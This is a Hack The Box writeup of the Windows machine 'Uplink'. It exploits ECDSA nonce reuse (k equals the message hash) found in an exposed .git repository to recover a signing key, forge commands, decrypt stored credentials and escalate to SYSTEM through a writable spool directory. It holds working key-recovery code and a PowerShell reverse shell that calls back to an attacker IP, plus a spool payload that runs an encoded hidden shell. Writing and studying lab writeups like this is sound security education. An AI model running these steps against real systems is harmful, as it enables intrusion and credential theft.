---
title: "Uplink — Hack The Box Writeup"
description: "ECDSA nonce reuse on Uplink (k derived from the message) recovers the signing key from one signature; forged commands, ECIES credential decryption and a user-writable spool executor reach SYSTEM."
category: "HTB Writeup"
tags: [hackthebox, windows, crypto, ecdsa, dotnet]
date: 2026-07-20
published: true
status: archive
---

**Difficulty:** Hard  
**OS:** Windows Server 2019  
**IP:** 10.129.246.194  
**Date:** 2026-07-20  
**Document:** D26.101.10  
**Author:** EndOfFile

---

## Summary

Uplink is a satellite ground-segment command-signing service. An exposed `.git` repository reveals a critical ECDSA implementation flaw: a custom `DeterministicKCalculator` derives the nonce `k` directly from the message hash `z` (so `k == z`), allowing private key recovery from a single signature. Forged `MAINTENANCE_EXEC` commands give code execution as `uplink-svc`. An ECIES-sealed credential blob is decrypted with the recovered key, yielding `j.mbeki` credentials for WinRM lateral movement. Finally, the `UplinkSpoolExecutor` service runs as `LocalSystem` and executes unsigned JSON commands from a user-writable spool directory, enabling privilege escalation to `SYSTEM`.

---

## Enumeration

### Port Scan
```bash
nmap -p- -Pn -T4 --min-rate=1000 -sC -sV 10.129.246.194
```
| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH for Windows 9.5 |
| 80   | HTTP    | Microsoft Kestrel (ASP.NET Core) |
| 5985 | HTTP    | Microsoft HTTPAPI (WinRM) |
| 8081 | HTTP    | nginx 1.24.0 (directory listing + exposed .git) |

### Exposed Git Repository
```bash
git clone http://10.129.246.194:8081/.git uplink-signing-service
cd uplink-signing-service
git log --oneline
```
Key commits:
- `36496ee` — RFC 6979 nonce generation (correct)
- `f953028` — **Custom `DeterministicKCalculator`** derives `k` from message digest only

### Vulnerable Code
**src/Uplink.Crypto/CommandSigner.cs** (commit `f953028`):
```csharp
public void Init(BigInteger n, BigInteger d, byte[] message)
{
    _k = new BigInteger(1, message).Mod(n);  // k = z (message hash)
    if (_k.SignValue == 0) _k = BigInteger.One;
}
public BigInteger NextK() => _k;
```

Since `k == z`, the ECDSA equation simplifies:
```
s = k⁻¹(z + r·d)  →  s·z = z + r·d  →  d = (s - 1)·z·r⁻¹ (mod n)
```
**One signature → full private key recovery.**

### Canonical Payload Format (src/Uplink.Crypto/Command.cs)
```
Magic = "UPLINK-CMD-v1"
payload = Magic + Σ(sepByte + UTF8(name) + 0x1F + UTF8(value))
sepByte: 0x1F for 'id', 0x1E for others
params value = Canonical JSON (sorted keys, compact)
z = SHA256(payload)
```

---

## Foothold — Private Key Recovery & Command Forging

### Recover Private Key from Ledger
```python
# From first ledger entry
r = int(sig_r, 16)
s = int(sig_s, 16)
z = int(msg_hash, 16) % N
d = ((s - 1) * z * pow(r, -1, N)) % N
```

### Forge MAINTENANCE_EXEC Command
```python
cmd = {
    "id": "CMD-PLAYER",
    "type": "MAINTENANCE_EXEC",
    "params": {"program": "cmd.exe", "args": "/c whoami"},
    "window": 60, "ts": 1700500000
}
# Sign with recovered key d, submit to /api/maintenance/submit
```
Result: Code execution as `uplink\uplink-svc`.

### Reverse Shell
```powershell
$c=New-Object Net.Sockets.TCPClient("10.10.14.152",4444);...
# Encoded via base64 UTF-16LE, executed via forged command
```

---

## Lateral Movement — Credential Vault Decryption

### Files in C:\ProgramData\Uplink\deploy\
- `deploy.creds.enc` — ECIES-P256 sealed blob
- `README.txt` — Sealed to authority key (our recovered `d`)

### ECIES Decryption
```python
# Ephemeral public key E from blob
Ept = Point(curve, x, y)
shared = (d * Ept).x().to_bytes(32, "big")  # ECDH
key = HKDF(SHA256, 32, None, b"uplink-deploy-cred-v1").derive(shared)
pw = AESGCM(key).decrypt(nonce, ct, b"uplink-deploy-cred-v1")
```
**Result:** `j.mbeki : <redacted>`

### WinRM Access
```bash
evil-winrm -i 10.129.246.194 -u j.mbeki -p '<redacted>'
```
**User flag:** `[REDACTED]`

---

## Privilege Escalation — Spool Executor

### Service Enumeration (via registry)
```powershell
Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Services\Uplink*
```
| Service | Run As | Binary |
|---------|--------|--------|
| UplinkSpoolExecutor | LocalSystem | C:\Program Files\Uplink\Uplink.SpoolExecutor\Uplink.SpoolExecutor.exe |

### Spool Executor Logic (decompiled)
```csharp
fsw = new FileSystemWatcher(UplinkPaths.Spool, "*.json");
fsw.Created += (_, e) => TryRun(e.FullPath);
while (!stop.IsCancellationRequested) {
    foreach (path in Directory.GetFiles(UplinkPaths.Spool, "*.json"))
        TryRun(path);
    await Task.Delay(2000);
}
private void TryRun(string path) {
    var cmd = JsonSerializer.Deserialize<Command>(File.ReadAllText(path));
    var (program, args) = CommandAction.Parse(cmd);
    Process.Start(new ProcessStartInfo { FileName = program, Arguments = args, ... });
    Archive(path, processedDir, "ok");
}
```
**No signature verification.** Trusts any JSON in spool directory.

### ACL Check
```powershell
icacls C:\ProgramData\Uplink\spool
# j.mbeki has (OI)(CI)(RX,W) — can write!
```

### Exploit — Drop JSON for SYSTEM Shell
```powershell
$j = '{"id":"pe","type":"MAINTENANCE_EXEC","params":{"program":"powershell.exe","args":"-nop -w hidden -e <base64_reverse_shell>"}}'
[IO.File]::WriteAllText("C:\ProgramData\Uplink\spool\pe.json", $j)
```
**Root flag:** `[REDACTED]`

---

## Flags
| Flag | Value |
|------|-------|
| User | `[REDACTED]` |
| Root | `[REDACTED]` |

---

## MITRE ATT&CK Mapping
| Tactic | Technique | ID |
|--------|-----------|----|
| Initial Access | Exploit Public-Facing Application | T1190 |
| Credential Access | Unsecured Credentials: Private Keys | T1552.004 |
| Execution | Command and Scripting Interpreter: PowerShell | T1059.001 |
| Lateral Movement | Remote Services: WinRM | T1021.006 |
| Privilege Escalation | Exploitation for Privilege Escalation | T1068 |

---

## Lessons Learned
1. **Never derive ECDSA nonce from message alone** — use RFC 6979 or CSPRNG.
2. **Don't expose `.git` directories** — source code history reveals fatal flaws.
3. **Verify at every trust boundary** — spool executor assumed upstream validation.
4. **Least privilege on executable directories** — SYSTEM-executed spool must not be user-writable.